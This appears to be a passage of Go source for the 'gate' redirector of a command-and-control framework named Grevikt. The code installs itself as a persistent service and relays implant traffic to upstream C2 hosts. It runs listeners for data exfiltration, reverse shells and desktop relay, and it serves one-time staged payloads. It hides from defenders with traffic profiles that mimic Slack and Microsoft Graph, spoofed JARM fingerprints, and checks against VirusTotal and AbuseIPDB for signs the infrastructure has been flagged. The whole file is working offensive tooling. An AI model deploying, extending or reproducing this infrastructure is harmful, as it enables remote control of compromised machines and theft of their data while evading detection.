	exe, _ := os.Executable()
	if runtime.GOOS == "windows" {
		out, err := exec.Command("sc", "create", "grevikt-gate",
			"binPath=", exe,
			"start=", "auto",
			"DisplayName=", "Grevikt Gate",
		).CombinedOutput()
		if err != nil {
			fmt.Fprintf(os.Stderr, "Failed to create service: %v\n%s\n", err, out)
			fmt.Fprintf(os.Stderr, "Try running as Administrator\n")
			os.Exit(1)
		}
		fmt.Printf("Service created: grevikt-gate\n%s\n", out)
		fmt.Println("  sc start grevikt-gate")
		fmt.Println("  sc stop grevikt-gate")
		return
	}
	if runtime.GOOS != "linux" {
		fmt.Fprintf(os.Stderr, "Service install only supported on Linux and Windows\n")
		os.Exit(1)
	}
	unit := fmt.Sprintf(`[Unit]
Description=Grevikt Gate
After=network.target

[Service]
Type=simple
ExecStart=%s
Restart=on-failure
RestartSec=5
LimitNOFILE=65535

[Install]
WantedBy=multi-user.target
`, exe)

	path := "/etc/systemd/system/grevikt-gate.service"
	if err := os.WriteFile(path, []byte(unit), 0644); err != nil {
		fmt.Fprintf(os.Stderr, "Failed to write service file: %v\n", err)
		fmt.Fprintf(os.Stderr, "Try running with sudo\n")
		os.Exit(1)
	}
	fmt.Printf("Service installed: %s\n", path)
	fmt.Println("  systemctl daemon-reload")
	fmt.Println("  systemctl enable --now grevikt-gate")
}

var acmeManager *autocert.Manager

func initAutoTLS(domain string) {
	cacheDir := filepath.Join(gateDir(), "certs")
	os.MkdirAll(cacheDir, 0700)

	acmeManager = &autocert.Manager{
		Prompt:     autocert.AcceptTOS,
		Cache:      autocert.DirCache(cacheDir),
		HostPolicy: autocert.HostWhitelist(domain),
	}

	go http.ListenAndServe(":80", acmeManager.HTTPHandler(nil))
	fmt.Printf("[gate] ACME challenge listener on :80 for %s\n", domain)
	fmt.Printf("[gate] Auto-TLS enabled for %s (certs cached in %s)\n", domain, cacheDir)
}

// ── Gap 120: Auto-Burn Detection ──

func startBurnDetection(cfg *gateConfig) {
	if cfg.BurnDomain == "" {
		return
	}
	fmt.Printf("[gate] Burn detection active for domain: %s\n", cfg.BurnDomain)

	go func() {
		client := saasHTTPClient(cfg)
		for {
			time.Sleep(6 * time.Hour)
			burned := false
			reasons := []string{}

			ips, err := net.LookupHost(cfg.BurnDomain)
			if err != nil {
				reasons = append(reasons, fmt.Sprintf("DNS lookup failed: %v", err))
				burned = true
			} else {
				myIPs := getLocalIPs()
				found := false
				for _, resolved := range ips {
					for _, my := range myIPs {
						if resolved == my {
							found = true
							break
						}
					}
				}
				if !found {
					reasons = append(reasons, fmt.Sprintf("Domain resolves to %v, not our IPs %v", ips, myIPs))
					burned = true
				}
			}

			if cfg.BurnVTKey != "" {
				score := checkVTIP(cfg.BurnVTKey, cfg.BurnDomain)
				if score > 3 {
					reasons = append(reasons, fmt.Sprintf("VirusTotal detections: %d", score))
					burned = true
				}
			}

			if cfg.BurnAbuseKey != "" {
				score := checkAbuseIPDB(cfg.BurnAbuseKey)
				if score > 50 {
					reasons = append(reasons, fmt.Sprintf("AbuseIPDB score: %d", score))
					burned = true
				}
			}

			if burned {
				fmt.Fprintf(os.Stderr, "[gate] BURN DETECTED: %v\n", reasons)
				body, _ := json.Marshal(map[string]interface{}{
					"gate_token": cfg.GateToken,
					"gate_id":    cfg.GateID,
					"status":     "burned",
					"reasons":    reasons,
				})
				base := saasBaseURL(cfg)
				req, _ := http.NewRequest("POST", base+"/api/gate/health/report",
					strings.NewReader(string(body)))
				if req != nil {
					req.Header.Set("X-Gate-Token", cfg.GateToken)
					req.Header.Set("Content-Type", "application/json")
					r, e := doUp(cfg, client, req)
					if e == nil && r != nil {
						r.Body.Close()
					}
				}
			}
		}
	}()
}

func getLocalIPs() []string {
	var result []string
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return result
	}
	for _, a := range addrs {
		if ipnet, ok := a.(*net.IPNet); ok && !ipnet.IP.IsLoopback() {
			if ipnet.IP.To4() != nil {
				result = append(result, ipnet.IP.String())
			}
		}
	}
	return result
}

func checkVTIP(apiKey, domain string) int {
	client := &http.Client{Timeout: 15 * time.Second}
	req, _ := http.NewRequest("GET",
		"https://www.virustotal.com/api/v3/domains/"+domain, nil)
	if req == nil {
		return 0
	}
	req.Header.Set("x-apikey", apiKey)
	resp, err := client.Do(req)
	if err != nil {
		return 0
	}
	defer resp.Body.Close()
	var result struct {
		Data struct {
			Attributes struct {
				LastAnalysisStats struct {
					Malicious int `json:"malicious"`
				} `json:"last_analysis_stats"`
			} `json:"attributes"`
		} `json:"data"`
	}
	json.NewDecoder(resp.Body).Decode(&result)
	return result.Data.Attributes.LastAnalysisStats.Malicious
}

func checkAbuseIPDB(apiKey string) int {
	myIPs := getLocalIPs()
	if len(myIPs) == 0 {
		return 0
	}
	client := &http.Client{Timeout: 15 * time.Second}
	req, _ := http.NewRequest("GET",
		"https://api.abuseipdb.com/api/v2/check?ipAddress="+myIPs[0], nil)
	if req == nil {
		return 0
	}
	req.Header.Set("Key", apiKey)
	req.Header.Set("Accept", "application/json")
	resp, err := client.Do(req)
	if err != nil {
		return 0
	}
	defer resp.Body.Close()
	var result struct {
		Data struct {
			AbuseConfidenceScore int `json:"abuseConfidenceScore"`
		} `json:"data"`
	}
	json.NewDecoder(resp.Body).Decode(&result)
	return result.Data.AbuseConfidenceScore
}

// ── Gap 121: Multiple Listeners ──

func startExtraListeners(cfg *gateConfig, cert tls.Certificate) {
	for _, l := range cfg.Listeners {
		entry := l
		switch entry.Proto {
		case "https":
			go func() {
				tcfg := &tls.Config{
					Certificates: []tls.Certificate{cert},
					MinVersion:   tls.VersionTLS12,
				}
				applyJARM(tcfg, cfg)
				if acmeManager != nil {
					tcfg.GetCertificate = acmeManager.GetCertificate
					tcfg.Certificates = nil
				}
				ln, err := tls.Listen("tcp", ":"+entry.Port, tcfg)
				if err != nil {
					fmt.Fprintf(os.Stderr, "[gate] extra https on :%s failed: %v\n", entry.Port, err)
					return
				}
				fmt.Printf("[gate] Extra HTTPS listener on :%s\n", entry.Port)
				srv := &http.Server{}
				srv.Serve(ln)
			}()
		case "http":
			go func() {
				fmt.Printf("[gate] Extra HTTP listener on :%s\n", entry.Port)
				http.ListenAndServe(":"+entry.Port, nil)
			}()
		case "tcp":
			go func() {
				tcfg := &tls.Config{
					Certificates: []tls.Certificate{cert},
					MinVersion:   tls.VersionTLS12,
				}
				applyJARM(tcfg, cfg)
				ln, err := tls.Listen("tcp", ":"+entry.Port, tcfg)
				if err != nil {
					fmt.Fprintf(os.Stderr, "[gate] extra tcp on :%s failed: %v\n", entry.Port, err)
					return
				}
				fmt.Printf("[gate] Extra TCP listener on :%s\n", entry.Port)
				for {
					conn, err := ln.Accept()
					if err != nil {
						break
					}
					go handleTCPTunnel(conn, cfg, "exfil")
				}
			}()
		case "dns":
			go func() {
				origDNS := cfg.DnsPort
				cfg.DnsPort = entry.Port
				startDNSListener(cfg)
				cfg.DnsPort = origDNS
			}()
		case "smb":
			go func() {
				origSMB := cfg.SmbPort
				cfg.SmbPort = entry.Port
				startSMBListener(cfg, cert)
				cfg.SmbPort = origSMB
			}()
		}
	}
}

// ── Gap 122: Rate Limiting ──

type rateLimiter struct {
	mu          sync.Mutex
	perIP       map[string]*ipTracker
	globalCount int64
	globalLimit int
	perIPLimit  int
	maxConns    int
}

type ipTracker struct {
	count    int
	conns    int64
	resetAt  time.Time
}

var limiter *rateLimiter

func initRateLimiter(cfg *gateConfig) {
	perIP := cfg.RatePerIP
	if perIP == 0 {
		perIP = 60
	}
	global := cfg.RateGlobal
	if global == 0 {
		global = 300
	}
	maxC := cfg.MaxConnsPerIP
	if maxC == 0 {
		maxC = 10
	}
	limiter = &rateLimiter{
		perIP:       make(map[string]*ipTracker),
		globalLimit: global,
		perIPLimit:  perIP,
		maxConns:    maxC,
	}

	go func() {
		for {
			time.Sleep(60 * time.Second)
			limiter.mu.Lock()
			now := time.Now()
			for ip, t := range limiter.perIP {
				if now.After(t.resetAt) {
					if t.conns <= 0 {
						delete(limiter.perIP, ip)
					} else {
						t.count = 0
						t.resetAt = now.Add(60 * time.Second)
					}
				}
			}
			atomic.StoreInt64(&limiter.globalCount, 0)
			limiter.mu.Unlock()
		}
	}()
}

func rateAllow(remoteAddr string) bool {
	if limiter == nil {
		return true
	}

	if atomic.AddInt64(&limiter.globalCount, 1) > int64(limiter.globalLimit) {
		return false
	}

	host, _, err := net.SplitHostPort(remoteAddr)
	if err != nil {
		host = remoteAddr
	}

	limiter.mu.Lock()
	defer limiter.mu.Unlock()

	t, ok := limiter.perIP[host]
	if !ok {
		t = &ipTracker{resetAt: time.Now().Add(60 * time.Second)}
		limiter.perIP[host] = t
	}

	t.count++
	if t.count > limiter.perIPLimit {
		return false
	}

	if t.conns >= int64(limiter.maxConns) {
		return false
	}

	return true
}

func rateTrackConn(remoteAddr string, delta int64) {
	if limiter == nil {
		return
	}
	host, _, err := net.SplitHostPort(remoteAddr)
	if err != nil {
		host = remoteAddr
	}
	limiter.mu.Lock()
	t, ok := limiter.perIP[host]
	if ok {
		t.conns += delta
	}
	limiter.mu.Unlock()
}

func addConnectionJitter() {
	ms := 100 + int(time.Now().UnixNano()%4900)
	time.Sleep(time.Duration(ms) * time.Millisecond)
}

// ── Gap 123: Payload Hosting ──

type hostedPayload struct {
	data      []byte
	oneTime   bool
	expiresAt time.Time
}

var (
	payloads   = make(map[string]*hostedPayload)
	payloadsMu sync.Mutex
)

func startPayloadCleanup() {
	go func() {
		for {
			time.Sleep(5 * time.Minute)
			payloadsMu.Lock()
			now := time.Now()
			for token, p := range payloads {
				if now.After(p.expiresAt) {
					delete(payloads, token)
				}
			}
			payloadsMu.Unlock()
		}
	}()
}

func payloadPut(w http.ResponseWriter, r *http.Request) {
	token := strings.TrimPrefix(r.URL.Path, "/payload/")
	if token == "" {
		http.Error(w, "missing token", 400)
		return
	}

	data, err := io.ReadAll(io.LimitReader(r.Body, 50*1024*1024))
	if err != nil || len(data) == 0 {
		http.Error(w, "bad body", 400)
		return
	}

	oneTime := r.URL.Query().Get("onetime") != "false"
	ttl := 3600
	if t := r.URL.Query().Get("ttl"); t != "" {
		if v, err := strconv.Atoi(t); err == nil && v > 0 {
			ttl = v
		}
	}

	payloadsMu.Lock()
	payloads[token] = &hostedPayload{
		data:      data,
		oneTime:   oneTime,
		expiresAt: time.Now().Add(time.Duration(ttl) * time.Second),
	}
	payloadsMu.Unlock()

	fmt.Printf("[gate] Payload stored: %s (%d bytes, ttl=%ds, onetime=%v)\n",
		token, len(data), ttl, oneTime)
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]interface{}{
		"ok": true, "token": token, "size": len(data),
	})
}

func payloadGet(w http.ResponseWriter, r *http.Request) {
	token := strings.TrimPrefix(r.URL.Path, "/payload/")
	if token == "" {
		http.NotFound(w, r)
		return
	}

	payloadsMu.Lock()
	p, ok := payloads[token]
	if ok && p.oneTime {
		delete(payloads, token)
	}
	payloadsMu.Unlock()

	if !ok || time.Now().After(p.expiresAt) {
		http.NotFound(w, r)
		return
	}

	addConnectionJitter()
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Length", strconv.Itoa(len(p.data)))
	w.Write(p.data)
	fmt.Printf("[gate] Payload served: %s (%d bytes) to %s\n", token, len(p.data), r.RemoteAddr)
}

// ── Gate-side staged payload hosting (disk-based, one-time URLs) ──

type diskPayloadEntry struct {
	path      string
	serves    int
	maxServes int
	expiresAt time.Time
}

var (
	diskPayloads   = make(map[string]*diskPayloadEntry)
	diskPayloadsMu sync.Mutex
)

func gatePayloadDir(cfg *gateConfig) string {
	d := cfg.PayloadDir
	if d == "" {
		d = filepath.Join(os.TempDir(), "grevikt_payloads")
	}
	os.MkdirAll(d, 0700)
	return d
}

func gatePayloadUpload(w http.ResponseWriter, r *http.Request, cfg *gateConfig) {
	data, err := io.ReadAll(io.LimitReader(r.Body, 100*1024*1024))
	if err != nil || len(data) == 0 {
		http.Error(w, "bad body", 400)
		return
	}

	uuid := make([]byte, 16)
	rand.Read(uuid)
	id := fmt.Sprintf("%x", uuid)

	dir := gatePayloadDir(cfg)
	fpath := filepath.Join(dir, id+".bin")
	if err := os.WriteFile(fpath, data, 0600); err != nil {
		http.Error(w, "write failed", 500)
		return
	}

	ttlHours := cfg.PayloadTTLHours
	if ttlHours <= 0 {
		ttlHours = 24
	}
	maxServes := cfg.PayloadMaxServes
	if maxServes <= 0 {
		maxServes = 1
	}

	diskPayloadsMu.Lock()
	diskPayloads[id] = &diskPayloadEntry{
		path:      fpath,
		serves:    0,
		maxServes: maxServes,
		expiresAt: time.Now().Add(time.Duration(ttlHours) * time.Hour),
	}
	diskPayloadsMu.Unlock()

	scheme := "https"
	host := r.Host
	rawURL := fmt.Sprintf("%s://%s/gate/payload/%s", scheme, host, id)
	fmt.Printf("[gate] disk payload stored: %s (%d bytes, ttl=%dh, max_serves=%d)\n",
		id, len(data), ttlHours, maxServes)

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]interface{}{
		"ok":   true,
		"id":   id,
		"url":  rawURL,
		"size": len(data),
	})
}

func gatePayloadGet(w http.ResponseWriter, r *http.Request, id string, cfg *gateConfig) {
	if id == "" {
		http.NotFound(w, r)
		return
	}

	diskPayloadsMu.Lock()
	entry, ok := diskPayloads[id]
	if !ok || time.Now().After(entry.expiresAt) {
		if ok {
			delete(diskPayloads, id)
			go os.Remove(entry.path)
		}
		diskPayloadsMu.Unlock()
		http.NotFound(w, r)
		return
	}
	entry.serves++
	fpath := entry.path
	if entry.serves >= entry.maxServes {
		delete(diskPayloads, id)
		go os.Remove(fpath)
	}
	diskPayloadsMu.Unlock()

	data, err := os.ReadFile(fpath)
	if err != nil {
		http.NotFound(w, r)
		return
	}

	fmt.Printf("[gate] disk payload served: %s (%d bytes) to %s\n", id, len(data), r.RemoteAddr)
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Length", strconv.Itoa(len(data)))
	w.Write(data)
}

func gatePayloadDelete(w http.ResponseWriter, r *http.Request, id string) {
	if id == "" {
		http.Error(w, "missing id", 400)
		return
	}

	diskPayloadsMu.Lock()
	entry, ok := diskPayloads[id]
	if ok {
		delete(diskPayloads, id)
	}
	diskPayloadsMu.Unlock()

	if ok {
		os.Remove(entry.path)
		fmt.Printf("[gate] disk payload deleted: %s\n", id)
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]interface{}{"ok": true, "found": ok})
}

func startDiskPayloadCleanup() {
	go func() {
		for {
			time.Sleep(10 * time.Minute)
			diskPayloadsMu.Lock()
			now := time.Now()
			for id, e := range diskPayloads {
				if now.After(e.expiresAt) {
					delete(diskPayloads, id)
					go os.Remove(e.path)
				}
			}
			diskPayloadsMu.Unlock()
		}
	}()
}

// ── Gap 124: Health Heartbeat ──

var gateStartTime = time.Now()
var totalConns int64

func startHeartbeat(cfg *gateConfig) {
	if cfg.GateID == "" {
		b := make([]byte, 8)
		rand.Read(b)
		cfg.GateID = hex.EncodeToString(b)
	}
	if cfg.Version == "" {
		cfg.Version = "1.0.0"
	}

	go func() {
		client := saasHTTPClient(cfg)
		base := saasBaseURL(cfg)

		for {
			time.Sleep(60 * time.Second)

			certExpiry := ""
			if acmeManager != nil {
				if c, err := acmeManager.GetCertificate(&tls.ClientHelloInfo{}); err == nil {
					if len(c.Certificate) > 0 {
						if parsed, err := x509.ParseCertificate(c.Certificate[0]); err == nil {
							certExpiry = parsed.NotAfter.Format(time.RFC3339)
						}
					}
				}
			}

			hb := map[string]interface{}{
				"gate_id":            cfg.GateID,
				"gate_token":         cfg.GateToken,
				"uptime_seconds":     int(time.Since(gateStartTime).Seconds()),
				"active_connections": atomic.LoadInt64(&activeConns),
				"total_connections":  atomic.LoadInt64(&totalConns),
				"version":            cfg.Version,
			}
			if certExpiry != "" {
				hb["cert_expiry"] = certExpiry
			}

			body, _ := json.Marshal(hb)
			req, _ := http.NewRequest("POST", base+"/api/gate/heartbeat",
				strings.NewReader(string(body)))
			if req == nil {
				continue
			}
			req.Header.Set("X-Gate-Token", cfg.GateToken)
			req.Header.Set("Content-Type", "application/json")

			resp, err := doUp(cfg, client, req)
			if err != nil {
				fmt.Fprintf(os.Stderr, "[gate] heartbeat failed: %v\n", err)
				continue
			}
			resp.Body.Close()
		}
	}()
}

func runGate(cfg *gateConfig, domain string) {
	if domain != "" {
		initAutoTLS(domain)
	}

	loadProfile(cfg)
	loadGeoFilter(cfg)
	startChainHealthCheck(cfg)
	initRateLimiter(cfg)
	startBurnDetection(cfg)
	startHeartbeat(cfg)
	startPayloadCleanup()
	startDiskPayloadCleanup()

	if cfg.NextHop != "" {
		fmt.Printf("[gate] Chaining through: %s\n", cfg.NextHop)
	}


	cert, err := generateSelfSignedCert()
	if err != nil {
		fmt.Fprintf(os.Stderr, "cert failed\n")
		os.Exit(1)
	}

	fmt.Printf("[gate] Transports: %v\n", cfg.Transports)

	if hasTransport(cfg, "http") && cfg.HttpPort != "" && cfg.HttpPort != "0" {
		go startHTTPProxy(cfg, cert)
		fmt.Printf("[gate] HTTPS proxy on :%s\n", cfg.HttpPort)
	}

	if hasTransport(cfg, "dns") {
		go startDNSListener(cfg)
	}

	if hasTransport(cfg, "smb") {
		go startSMBListener(cfg, cert)
	}

	if hasTransport(cfg, "icmp") {
		go startICMPListener(cfg)
	}

	if hasTransport(cfg, "ws") {
		go startWSListener(cfg)
	}

	if hasTransport(cfg, "tcp") {
		startTCPListener := func(port, connType string) {
			if port == "" || port == "0" {
				return
			}
			l, err := net.Listen("tcp", ":"+port)
			if err != nil {
				fmt.Fprintf(os.Stderr, "tcp %s listen on :%s failed: %v\n", connType, port, err)
				return
			}
			fmt.Printf("[gate] TCP %s on :%s\n", connType, port)
			go func() {
				for {
					conn, err := l.Accept()
					if err != nil {
						break
					}
					go handleTCPTunnel(conn, cfg, connType)
				}
			}()
		}

		startTCPListener(cfg.ListenPort, "exfil")
		if cfg.ShellPort != "" && cfg.ShellPort != "0" && cfg.ShellPort != cfg.ListenPort {
			startTCPListener(cfg.ShellPort, "shell")
		}
		if cfg.DesktopPort != "" && cfg.DesktopPort != "0" && cfg.DesktopPort != cfg.ListenPort {
			startTCPListener(cfg.DesktopPort, "desktop")
		}
	}

	if len(cfg.Listeners) > 0 {
		startExtraListeners(cfg, cert)
	}

	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, syscall.SIGINT, syscall.SIGTERM)
	<-sigCh
}

func splitHosts(raw string) []string {
	out := []string{}
	for _, part := range strings.Split(raw, ",") {
		part = strings.TrimSpace(part)
		if part != "" {
			out = append(out, part)
		}
	}
	return out
}

func main() {
	saas := flag.String("saas", "", "SaaS host (e.g. your.saas.domain)")
	upstreams := flag.String("upstreams", "", "Comma-separated upstream C2 hosts, tried in order on failure")
	port := flag.String("port", "443", "HTTPS listen port")
	token := flag.String("token", "", "Gate authentication token")
	domain := flag.String("domain", "", "Domain for auto-TLS (Let's Encrypt)")
	transports := flag.String("transports", "http,tcp", "Comma-separated transports")
	tcpPort := flag.String("tcp-port", "4443", "TCP exfil listener port")
	shellPort := flag.String("shell-port", "4444", "TCP shell listener port")
	upstreamTLS := flag.Bool("upstream-tls", true, "Use TLS for SaaS upstream")
	saasPort := flag.String("saas-port", "8443", "SaaS upstream port")
	service := flag.Bool("install-service", false, "Install systemd service and exit")
	nextHop := flag.String("next-hop", "", "Next gate in chain (host:port)")
	nextHopTLS := flag.Bool("next-hop-tls", true, "Use TLS for next hop")
	profile := flag.String("profile", "", "Malleable profile (slack_webhook, google_api, microsoft_graph)")
	profileFile := flag.String("profile-file", "", "Path to custom malleable profile JSON")
	denyFile := flag.String("deny-ips", "", "Path to IP deny list file")
	jarm := flag.String("jarm", "", "JARM mode (random, mimic_nginx, mimic_apache, mimic_iis)")
	burnDomain := flag.String("burn-domain", "", "Domain to monitor for burn detection")
	burnVT := flag.String("burn-vt-key", "", "VirusTotal API key for burn detection")
	burnAbuse := flag.String("burn-abuse-key", "", "AbuseIPDB API key for burn detection")
	rateIP := flag.Int("rate-per-ip", 60, "Max connections per IP per minute")
	rateGlobal := flag.Int("rate-global", 300, "Max total connections per minute")
	maxConns := flag.Int("max-conns-per-ip", 10, "Max concurrent connections per IP")
	gateID := flag.String("gate-id", "", "Gate identifier for heartbeat")
	dnsPort := flag.String("dns-port", "", "DNS transport listener port (empty = off)")
	smbPort := flag.String("smb-port", "", "SMB transport listener port (empty = off)")
	wsPort := flag.String("ws-port", "", "WebSocket transport listener port (empty = off)")
	desktopPort := flag.String("desktop-port", "", "Desktop relay listener port (empty = off)")
	icmpOn := flag.Bool("icmp", false, "Enable the ICMP transport listener (needs root)")
	flag.Parse()

	if *service {
		installService()
		return
	}

	var cfg *gateConfig
	var usedDomain string

	if *saas != "" {
		cfg = &gateConfig{
			SaasHost:    *saas,
			SaasHosts:   splitHosts(*upstreams),
			SaasPort:    *saasPort,
			ListenPort:  *tcpPort,
			ShellPort:   *shellPort,
			DesktopPort: *desktopPort,
			DnsPort:     *dnsPort,
			SmbPort:     *smbPort,
			WsPort:      *wsPort,
			IcmpEnabled: *icmpOn,
			UpstreamTLS: *upstreamTLS,
			HttpPort:    *port,
			GateToken:   *token,
			Transports:  strings.Split(*transports, ","),
			NextHop:     *nextHop,
			NextHopTLS:  *nextHopTLS,
			Profile:     *profile,
			ProfileFile: *profileFile,
			DenyIPsFile:   *denyFile,
			JarmMode:      *jarm,
			BurnDomain:    *burnDomain,
			BurnVTKey:     *burnVT,
			BurnAbuseKey:  *burnAbuse,
			RatePerIP:     *rateIP,
			RateGlobal:    *rateGlobal,
			MaxConnsPerIP: *maxConns,
			GateID:        *gateID,
		}
		usedDomain = *domain
		if err := saveConfigFile(cfg); err != nil {
			fmt.Fprintf(os.Stderr, "[gate] warning: could not save config: %v\n", err)
		} else {
			fmt.Printf("[gate] Config saved to %s\n", configPath())
		}
	} else {
		var err error
		cfg, err = decryptConfig()
		if err != nil {
			cfg, err = loadConfigFile()
			if err != nil {
				fmt.Fprintf(os.Stderr, "Usage: gate --saas <host> [--port 443] [--token <token>] [--domain <domain>]\n")
				fmt.Fprintf(os.Stderr, "       Or run a pre-built gate binary with embedded config.\n")
				fmt.Fprintf(os.Stderr, "       Or place config at %s\n", configPath())
				os.Exit(1)
			}
			fmt.Printf("[gate] Loaded config from %s\n", configPath())
		}
	}

	startUpstreamWatch(cfg)
	if hosts := upstreamHosts(cfg); len(hosts) > 1 {
		fmt.Printf("[gate] upstream failover over %v\n", hosts)
	}
	runGate(cfg, usedDomain)
}
